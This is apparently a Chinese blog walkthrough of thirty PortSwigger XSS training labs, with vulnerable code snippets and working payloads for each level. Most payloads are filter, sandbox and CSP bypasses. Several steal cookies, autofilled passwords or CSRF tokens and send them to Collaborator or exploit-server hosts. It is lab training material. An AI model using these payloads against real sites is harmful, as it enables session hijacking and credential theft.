---
title: PortSwigger XSS 靶场
categories:
  - 2026极客
  - Web
tags:
  - XSS
  - 靶场
description: web 靶场
abbrlink: 4f09ab4f
date: 2026-12-27 20:24:00
---

<!-- more -->

## 1. 第一关

- 反射型，无过滤

## 2. 第二关

- 存储型，无过滤

## 3. 第三关

- 前端查询源码：

```html
<script>
    function trackSearch(query) {
        document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
    }
    var query = (new URLSearchParams(window.location.search)).get('search');
    if(query) {
        trackSearch(query);
    }
</script>
```

- DOM 型无过滤；搜索结果与评论都经过实体编码后展示，服务端模板回显处无法注入
- 查询动作的代码直接把 URL 参数拼进 `document.write`，存在注入点
- 提前闭合 `document.write` 中的 `img` 标签，让后面的 `<script>` 逃逸出来
- 真正的查询由后端完成，该函数只负责记录跟踪
- F12 的“元素”面板可直接查看解析后的 DOM，对前端分析降噪明显

## 4. 第四关

- 输出点改为 `innerHTML`，不能直接执行 `<script>`，也没有可逃逸的标签
- 改用事件属性，输入 `<img src=null onerror=alert(1)>` 即可

## 5. 第五关

- 超链接注入：feedback 页面无过滤提取 `returnPath` 参数作为链接地址，初始值为 `/`，本意是点击 back 返回主页
- `.attr()` 不解析 HTML，输入被当作原始文本，闭合逃逸失效
- 改用 `javascript:` 伪协议，payload：`javascript:alert(1)`

## 6. 第六关

- 前端监听 `hashchange` 的源码：

```html
<script>
    $(window).on('hashchange', function(){
        var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
        if (post) post.get(0).scrollIntoView();
    });
</script>
```

- jQuery 选择器注入
- 前端监听 `hashchange`，把 `#` 后的内容 URL 解码后拼进 jQuery 选择器，在 class 为 `blog-list` 的 section 中筛选 h2 文本包含该内容的项，并滚动到对应位置
- 低版本 jQuery 遇到含 HTML 标签的字符串会当作 HTML 解析并创建 DOM 元素，而非纯选择器文本
- 直接在 `#` 后写 script 不触发弹窗，改用 `img` 事件属性，本地触发成功但未通关：通关条件是让模拟受害者的浏览器弹窗，需要自动改变 `#` 后的内容
- 逻辑绑定在 `hashchange` 上，页面加载时 hash 已固定，不会触发；先用 `<iframe>` 预加载页面，加载完成后在 `onload` 中修改 `src` 追加 payload
- payload：

```html
<iframe src="https://0aab005704cc84b7830a19ce0006007b.web-security-academy.net/#" onload="this.src += '<img src=x onerror=alert(1)>'"></iframe>
```

- 把 payload 放进攻击服务器，选择 deliver exploit to victim 即可

## 7. 第七关

- 反射点在搜索框，`<input type=text placeholder='Search the blog...' name=search value="...">`
- 尖括号被编码为 `&lt;`、`&gt;`，无法创建新标签，只能提前闭合 `value` 属性，在已有标签内追加事件属性
- payload：`" onmouseover="alert(1)`
- `onclick` 也能触发，但不判定通关

## 8. 第八关

- 引号被编码，无法闭合属性逃逸
- 评论中的网址会被插入超链接标签，且内容可控，改用 `javascript:` 伪协议

## 9. 第九关

- 前端对网址做了 `pattern="(http:|https:).+"` 校验
- 抓包改包，或用 F12 删除本地 DOM 限制，均返回 `invalid website`，说明后端也做了校验，注入点不在这里
- 重新查看前端源码：输入先被单引号包裹，再经 `document.write` 编码后拼进追踪统计；保存的网址处也有编码
- 目标转为在变量取值时触发：后端编码尖括号，无法新建标签，但单引号上下文仍可闭合
- payload：`'-alert(1)-'`
- **原理**
  - 两端的 `'` 闭合字符串，中间的减号让解析器进入算术运算状态，先对 `alert(1)` 求值并执行
  - 减号把两段字符串连接成表达式 `'' - alert(1) - ''`，避免两个字符串直接相邻报语法错误
- `';alert(1)//` 同样可行：闭合整句后插入新语句，借用上下文的 `script` 标签

## 10. 第十关

- 查询库存页面的前端源码：

```html
var stores = ["London","Paris","Milan"];
var store = (new URLSearchParams(window.location.search)).get('storeId');
document.write('<select name="storeId">');
if(store) {
    document.write('<option selected>'+store+'</option>');
}
for(var i=0;i<stores.length;i++) {
    if(stores[i] === store) {
        continue;
    }
    document.write('<option>'+stores[i]+'</option>');
}
document.write('</select>');
```

- 取 URL 参数 `storeId`，用 `document.write` 拼进下拉选项，无过滤
- 先闭合 `select` 标签，再写事件属性，payload：`&storeId=</select><img src=null onerror=alert(1) >`

## 11. 第十一关

- AngularJS 框架：`ng-app` 是启动标记，带有 `ng-app` 的节点会被框架接管做模板处理，`{{表达式}}` 为插值语法，自动计算并执行
- AngularJS 有自己的表达式作用域，`alert` 这类全局函数不在作用域内，直接调用会报错
- 需要沿对象链取到 `Function` 再执行：
  - `{{constructor.constructor('alert(1)')()}}`
  - `{{$on.constructor('alert(1)')()}}`
- **原理**
  - `constructor` 是对象的构造函数
  - `constructor.constructor` 指向 `Function`
  - `Function('alert(1)')()` 动态创建并执行函数，调用全局 `alert(1)`
- 主体标签含有 `ng-app`，直接在输入框注入即可

## 12. 第十二关

- 前端源码 `searchResults.js`：

```js
function search(path) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            eval('var searchResultsObj = ' + this.responseText);
            displaySearchResults(searchResultsObj);
        }
    };
    xhr.open("GET", path + window.location.search);
    xhr.send();
```

- 反射型 DOM，输入被处理为 `search-results` 回显
- 请求完成且状态码为 200 时，直接 `eval` 响应文本
- 目标为获取响应体结构，再按结构构造闭合逃逸，注入执行语句
- F12 网络面板中 `search-results?search=xx` 的响应为 `{"results":[],"searchTerm":"xx"}`，可知输入落在 `searchTerm` 的字符串值内
- 逐字符测绘转义黑名单，发现反斜杠 `\` 本身未被转义，可用它逃逸字符串

## 13. 第十三关

- 评论页前端源码：

```js
function loadComments(postCommentPath) {
    let xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            let comments = JSON.parse(this.responseText);
            displayComments(comments);
        }
    };
    xhr.open("GET", postCommentPath + window.location.search);
    xhr.send();
    function escapeHTML(html) {
        return html.replace('<', '&lt;').replace('>', '&gt;');
    }
```

- 存储型 DOM：评论页源码中，前端取回数据后调用 `JSON.parse(this.responseText)` 转为数组
- `JSON.parse` 不同于 `eval`，只按 JSON 语法解析，不把内容当代码执行
- 漏洞在 `escapeHTML`：用 `replace` 转义尖括号，但只替换第一次出现的 `<` 和 `>`
- 后端同时对 `/` 做了实体编码，闭合标签不可行，改用 `img` 事件属性
- 在 payload 前加一对空尖括号 `<>`，让第一次替换作用在空标签上，后面的真正标签不再被处理
- payload：`<><img src=null onerror=alert(1)>`

## 14. 第十四关

- 提示禁止几乎所有标签、属性、方法
- Burp 爆破标签，返回 200 的只有 `body`
- 用 `<body $$=x>` 继续爆破属性，返回 200 的数量较多

![爆破可用属性](01-level14-bruteforce.png)

- 选用加载时自动触发的 `onresize`（页面尺寸变化时触发）
- 用 `iframe` 预加载页面，`onload` 中改变框体宽度触发 `onresize`
- payload：

```html
<iframe src="https://0acb0051042f55ca89eacda6007a0068.web-security-academy.net/?search=%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>
```

- 解码后为：预加载一个带 `body onresize=print()` 的页面，加载完成后改变页面尺寸触发执行

## 15. 第十五关

- 提示禁止除自定义标签外的所有标签
- 非标准标签在 HTML5 解析时创建为 `HTMLUnknownElement`，正常进入 DOM 树，具备全局属性与全局事件
- 用自定义 `<xss>` 标签配合全局事件 `onfocus`，两种触发方式：
  - `tabindex="1"` 让标签进入 Tab 顺序变为可聚焦元素，`autofocus` 在页面加载时自动聚焦：`<xss tabindex="1" autofocus onfocus="alert(document.cookie)">`
  - URL 锚点：设置 `id="x"`，浏览器加载后滚动并聚焦到该元素：`<xss id="x" tabindex="1" onfocus="alert(document.cookie)">`
- 写一个页面用 `<script>` 做 `location` 重定向
- `autofocus` payload 实测成功：

```html
<script>location = 'https://0a23008403d426e180ab44e4006500ea.web-security-academy.net/?search=%3Cxss+tabindex%3D1+autofocus+onfocus%3Dalert%28document.cookie%29%3E';</script>
```

- `#x` 方案失败，排错发现 `#` 不能编码，编码后会被当作查询参数的一部分；修正后成功：

```html
<script>location = 'https://0ad500c603b5b5c1819549ee00be006b.web-security-academy.net/?search=%3Cxss%20id%3D%22x%22%20tabindex%3D%221%22%20onfocus%3D%22alert(document.cookie)%22%3E#x';</script>
```

## 16. 第十六关

- Burp 爆破出可用标签：`animatetransform`、`image`、`svg`、`title`
- 用 `svg` + `animatetransform` 继续爆破出可用事件 `onbegin`
- `svg` 常见的 `onload` 与 `script` 解析实体两种用法都被禁，改用 `animatetransform`
- **原理**
  - `svg` 标签让浏览器进入 SVG 解析环境，只有在该环境中 `animatetransform` 才被当作 SVG 动画元素
  - 动画开始播放时自动触发 `onbegin`
- payload：`<svg><animatetransform onbegin=alert(1)>`

## 17. 第十七关

- 输入被反射到规范链接（canonical link）标签中，尖括号被转义，无法新建标签；引号未转义，可提前闭合属性
- 追加 `accesskey='x' onclick='alert(1)'`
- **原理**
  - `accesskey` 是全局属性，为元素绑定快捷键；link 元素不在页面上显示，无法直接点击
  - Chrome 中按下对应的组合键会激活该元素，触发 `onclick`
- payload：`%27accesskey%3D%27x%27onclick%3D%27alert(1)`

## 18. 第十八关

- 变量定义处的前端源码：

```js
var searchTerms = '<script>alert(1)</script>';
document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
```

- 单引号与反斜杠都被转义，无法通过转义反斜杠闭合字符串
- 常规输入后查看源码：`document.write` 处的输入经过编码，模板固定，只改变参数值，该处无法逃逸
- 变量定义处直接取值且未过滤，输入被原样放进 `<script>` 内的 JS 字符串
- 用 `</script>` 提前闭合脚本块，再开新的 `<script>`
- payload：`</script><script>alert(1)</script>`

## 19. 第十九关

- 尖括号、双引号被编码，单引号被转义，但反斜杠本身未转义
- 输入反斜杠抵消转义，再闭合单引号逃逸；分号结束语句，在 `script` 内执行 `alert`，末尾 `//` 注释掉剩余语句
- payload：`\';alert(1)//`

## 20. 第二十关

- 存储型：尖括号、双引号被编码，单引号、反斜杠被转义，没有直接闭合逃逸的空间
- 发普通评论后发现网址会被插入为超链接元素，并带有 `onclick` 事件
- 事件属性值会在交给 JS 执行前先被 HTML 解析器解码，用 `&apos;` 表示单引号可绕过单引号转义
- payload：`http://www.q.com&apos;);alert(1)//`
- 能正常弹窗，但题目未判定通关

## 21. 第二十一关

- 单双引号、尖括号、反斜杠、反引号均被编码，常规闭合逃逸失效
- 输入被放进模板字符串中；模板字符串支持 `${表达式}` 插值，表达式会被求值执行
- payload：`${alert(1)}`

## 22. 第二十二关

- 存储型 XSS，目标是窃取 bot 的 cookie 并登录其账号
- bot 只能出网到 Burp 内置 Collaborator，外带地址使用 Collaborator 域名
- cookie 中的特殊字符会截断请求，先经 `encodeURIComponent` 编码再拼进查询串
- payload：

```html
<script>new Image().src="https://1pr60xazfuegfa2qg5b3lv9gy74ysqgf.oastify.com/?c="+encodeURIComponent(document.cookie);</script>
```

- Collaborator 收到请求，解码 `c` 参数得到 `secret=xwPajjJBw6iwBQ2jnhu0Gba5z5HnDe24; session=pQ54E2pWbneiCvDx4le9NiNJi2Fulacl`
- 用解析出的 `session` 登录，通关

## 23. 第二十三关

- 目标是通过密码管理器的自动填充获取账号密码
- 在评论中注入 `username` 与 `password` 两个输入框，密码管理器自动填入后，密码框的 `onchange` 触发外带
- 用 `new Image().src` 把 `username.value` 与 `this.value` 拼到 Collaborator 的查询串中
- payload：

```html
<input name=username id=username><input type=password name=password onchange="if(this.value.length) new Image().src='http://1pr60xazfuegfa2qg5b3lv9gy74ysrgg.oastify.com/?u='+encodeURIComponent(username.value)+'&p='+encodeURIComponent(this.value)">
```

- `if(this.value.length)` 保证输入框有值时才发送，避免空值请求
- Collaborator 请求中出现 `u=administrator&p=ainh6n05shmdxi13u04y`：

![Collaborator 收到账号密码](02-level23-collaborator.png)

- 用该账号密码登录，通关

## 24. 第二十四关

- 存储型 XSS，目标是在 CSRF 防护开启的情况下修改 bot 的邮箱
- XSS 在 bot 的页面上下文中执行，可直接读取页面里的 csrf token，再带着 token 发 POST 请求，使 CSRF 防护失效
- `new Image` 只能发 GET，改用 `XMLHttpRequest`：先 GET `/my-account` 取 token，再 POST `/my-account/change-email`
- payload：

```html
<script>
  var req = new XMLHttpRequest();
  req.onload = function() {
    var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
    var changeReq = new XMLHttpRequest();
    changeReq.open('POST', '/my-account/change-email', true);
    changeReq.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    changeReq.send('csrf=' + token + '&email=test@test.com');
  };
  req.open('GET', '/my-account', true);
  req.send();
</script>
```

- 请求处理器用正则取出 `/my-account` 响应中的 `csrf` 值，再作为参数提交新邮箱

## 25. 第二十五关

- 漏洞为客户端模板注入：服务端遍历 GET 参数，把参数名直接交给 `$parse` 当 Angular 表达式编译执行
- 参数值中的引号会被实体编码，表达式里写不了字符串字面量，`$eval` 也被禁用
- payload：

```text
https://<LAB>.web-security-academy.net/?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,49,125,32,125,32,125,59,97,108,101,114,116,40,49,41,47,47)=1
```

- URL 中各部分的作用：
  - `&` 必须裸写，用于切出第二个参数，让整段表达式成为参数名；写成 `%26` 后会落回 `search` 的值，既超过 120 字符限制，也不会进入 `$parse`
  - `%3d` 必须编码，避免服务器按原始 `=` 提前拆开参数名；参数名解码后才还原为 `charAt=[].join`
  - 末尾裸 `=1` 只是 URL 参数分隔符，给出第二个参数的值，不进入 `$parse` 表达式
- **原理**
  - 无引号构造 `String`：`$scope.query` 沿原型链继承 `toString()`，调用后得到字符串，再取 `.constructor` 得到 `String`；沙箱的 `ensureSafeObject` 只拦自引用 Function、`window`、DOM 节点等，不拦 `String`
  - `String.fromCharCode(...)` 用 ASCII 码拼出任意字符串，避开引号过滤；上面的数字串解码为 `x=1} } };alert(1)//`
  - `toString().constructor.prototype.charAt=[].join` 破坏词法判断：Angular 1.4.4 的 `lex()` 用 `s.charAt(i)` 取字符判断是否为合法标识符，替换后变成 `[].join.call(s, i)`，返回超长字符串；`"a" <= ch && ch <= "z"` 对首位为字母的长串恒真，`}`、`;`、`(`、`/` 全被当成合法标识符字符
  - `[1]|orderBy:...` 是二次编译入口：`|` 是 Angular 过滤器语法，`orderBy` 会把冒号后的谓词字符串再交给 `$parse` 编译，相当于沙箱内的二次求值；必须先完成 `charAt` 污染，`orderBy` 二次编译时才不报错，顺序不能反
  - 生成代码体外层有三层花括号，三个 `}` 依次闭合 `if(s){`、`if(!(v6)){`、`var fn=function(...){`，让 `alert(1)` 落到顶层执行，`//` 注释剩余代码
  - 沙箱不按名字黑名单拦 `alert`，而在 `ensureSafeMemberName`、`ensureSafeObject`、`ensureSafeFunction` 中检查危险属性与调用；因此要跳出 `$scope` 作用域，才能调用全局 `alert`
- 黑盒探测花括号层数：故意让 `new Function` 报语法错，Chrome 控制台会打印出错的整行生成代码，括号结构直接暴露；把 `fromCharCode` 的参数缩为只生成 `x=1}` 的 `120,61,49,125` 即可测层数

```text
?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,49,125)=1
```

## 26. 第二十六关

- 同时受 CSP（`script-src 'self'`，禁内联 `<script>` 与 `on*` 原生事件属性，允许同源脚本）和 AngularJS 沙箱限制
- Angular 检测到 CSP 后进入 CSP 模式，更换表达式解析方式，避免使用 `Function` 构造函数，第 25 关的 `charAt` 污染加 `orderBy` 二次编译失效
- 把下面的跳转脚本放进 exploit server 的 Body，Store 后 Deliver，域名替换为当前靶场：

```html
<script>
location='https://<LAB>.web-security-academy.net/?search=%3Cinput%20id=x%20ng-focus=$event.composedPath()|orderBy:%27(z=alert)(document.cookie)%27%3E#x';
</script>
```

- 解码后的注入点为 `<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>#x`
- **原理**
  - `ng-focus` 是 Angular 指令属性，表达式由 Angular 内部解析执行，不走内联脚本，因此绕过 CSP
  - `$event` 是事件指令注入的事件对象；`$event.composedPath()` 返回事件传播路径数组 `[input, ..., body, html, document, window]`，最后一项是 `window`，把 `window` 藏进数组以避开显式引用检查
  - `|orderBy:'...'` 遍历左侧数组并对每一项求值谓词；遍历到 `window` 时，谓词在 window 作用域下执行
  - 谓词写成 `(z=alert)(document.cookie)`：先把全局 `alert` 赋给变量 `z`，再通过 `z(...)` 间接调用，避开沙箱对 `window` 直接调用的检查
  - `#x` 是 URL 锚点，浏览器加载后自动聚焦 `id=x` 的元素触发 `ng-focus`；`#` 必须裸写，编码成 `%23` 会被当成查询参数的一部分，因此借助 exploit server 跳转

## 27. 第二十七关

- 事件属性与超链接被禁，`<svg>` 的 `animate` 标签仍可用
- `<a>` 标签本身不写 `href`，由 `animate` 在页面加载后动态写入，WAF 放行
- payload：

```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a>
```

- `attributeName=href` 动态修改父级 `<a>` 的 `href` 属性，`values` 写入 `javascript:` 伪协议，点击 `Click me` 触发

## 28. 第二十八关

- 输入被拼进 `Back to Blog` 链接的 `javascript:` URL 中，作为 `fetch` 的请求体
- 源码结构：

```html
<a href="javascript:fetch('/analytics', {method:'post',body:'/post?postId=4'}).finally(_ => window.location = '/')">Back to Blog</a>
```

- 初始思路为闭合逃逸，但圆括号、空格、方括号、尖括号、双引号均被拦截
- 改用参数注入：闭合 `body` 字符串和对象，给 `fetch` 追加实参
- payload：

```text
'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'
```

- 拼接后的调用等价于：

```js
fetch('/analytics',
  {method:'post', body:'/post?postId=5'},
  x = x => { throw/**/onerror=alert, 1337 },
  toString = x,
  window + '',
  {x: ''}
).finally(...)
```

- **原理**
  - JS 调用函数前从左到右求值所有实参，新增实参在 `fetch` 执行前就会先执行
  - `x=x=>{throw/**/onerror=alert,1337}` 定义箭头函数 `x`；`/**/` 是内联注释，用来代替空格绕过空格过滤
  - `throw` 后的逗号表达式先执行 `onerror=alert`，再抛出 `1337`；未捕获异常触发 `onerror` 调用 `alert(1337)`，不用写 `alert()` 的括号，绕开圆括号拦截
  - `toString=x` 把全局 `toString` 指向 `x`；`window+''` 触发对象转字符串，调用 `window.toString` 即 `x`，等效于 `x()`，同样不需要写括号
  - 末尾 `{x:'` 与页面原有剩余代码拼回合法语法

## 29. 第二十九关

- 用题目提供的账号登录，编辑邮箱页面的表单以 POST 发往 `/my-account/change-email`，含隐藏字段 `csrf`；目标是获取 bot 的 csrf token 或借 bot 的会话提交
- 页面 `email` 输入框的 `value` 直接拼接 URL 参数，可用双引号闭合逃逸
- 初始 DOM 中 `value` 为空：

![email 输入框初始 DOM](03-level29-email-input.png)

- 传入 `?email=1@qq.com` 后，输入值被拼进 `value` 属性并回显在 DOM 中：

![email 参数拼进 value](04-level29-email-reflect.png)

- CSP 没有限制 `form-action` 与 `navigate-to`，表单的提交目标不受限
- 方法一：闭合后注入提交按钮，`formaction` 覆盖表单 `action` 指向 exploit server，`formmethod="get"` 覆盖原 POST，使 `email` 与 `csrf` 一起进入查询串发往攻击服务器
- 放入 exploit server 的脚本：

```html
<script>
location = 'https://0ae000530457c7c381db94940093008e.web-security-academy.net/my-account?email=foo%40bar%22%3E%3Cbutton+formaction%3D%22https%3A%2F%2Fexploit-0a1d0098041fc75a813193a3011c00e8.exploit-server.net%2Fexploit%22+formmethod%3D%22get%22%3EClick+me%3C%2Fbutton%3E';
</script>
```

- 解码后为 `/my-account?email=foo@bar"><button formaction="https://exploit-.../exploit" formmethod="get">Click me</button>`
- bot 点击后，exploit server 的访问日志得到 `csrf`：`eBbqPmD2Z9gBHVeJ0uUx5tQvmBHt1oOY`
- **原理**
  - `formaction` 与 `formmethod` 是提交按钮的覆盖属性，按钮必须位于 `<form>` 内部才会生效；它们临时覆盖所在表单的 `action` 和 `method`
  - 只改 `formaction` 不改 `formmethod` 时，token 仍在 POST 请求体里；exploit server 的访问日志只记录请求行，不记录请求体，日志里只有 `POST /exploit`，看不到 token
  - 两个属性一起写，GET 请求行才会带出 `email` 与 `csrf`
- 方法二：拿到 token 也无法登录 bot，因为缺少 bot 的 session；改为直接注入提交按钮，沿用原表单的 `action`、`method` 与隐藏字段 `csrf`，借 bot 的浏览器提交
- 脚本：

```html
<script>
location = 'https://0ae000530457c7c381db94940093008e.web-security-academy.net/my-account?email=hacker%40evil-user.net%22%3E%3Cbutton+type%3D%22submit%22%3EClick+me%3C%2Fbutton%3E';
</script>
```

- 解码后为 `/my-account?email=hacker@evil-user.net"><button type="submit">Click me</button>`
- bot 点击按钮后以自身会话和页面隐藏的 `csrf` 提交，邮箱改为 `hacker@evil-user.net`
- 也尝试过悬空标记：常规悬空标记被 CSP 拦截；改用 `<base target='` 可把含 `csrf` 的后续 HTML 吞进 `window.name`，再由攻击服务器读取，但流程更长，最终采用提交按钮方案

## 30. 第三十关

- 响应头 CSP 直接把可控的 `token` 值拼进去，可注入新指令覆盖原规则
- payload：

```text
https://<LAB>.web-security-academy.net/?search=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&token=;script-src-elem%20%27unsafe-inline%27
```

- **原理**
  - `script-src` 控制页面所有脚本来源，包括 `<script>` 标签与事件处理器
  - `script-src-elem` 是 Chrome 75+ 引入的细粒度指令，只控制 `<script>` 标签，优先级高于 `script-src`
  - `'unsafe-inline'` 允许内联脚本；注入 `;script-src-elem 'unsafe-inline'` 覆盖原规则对 `<script>` 元素的限制
  - 页面本身的 `<script>alert(1)</script>` 因此得以执行
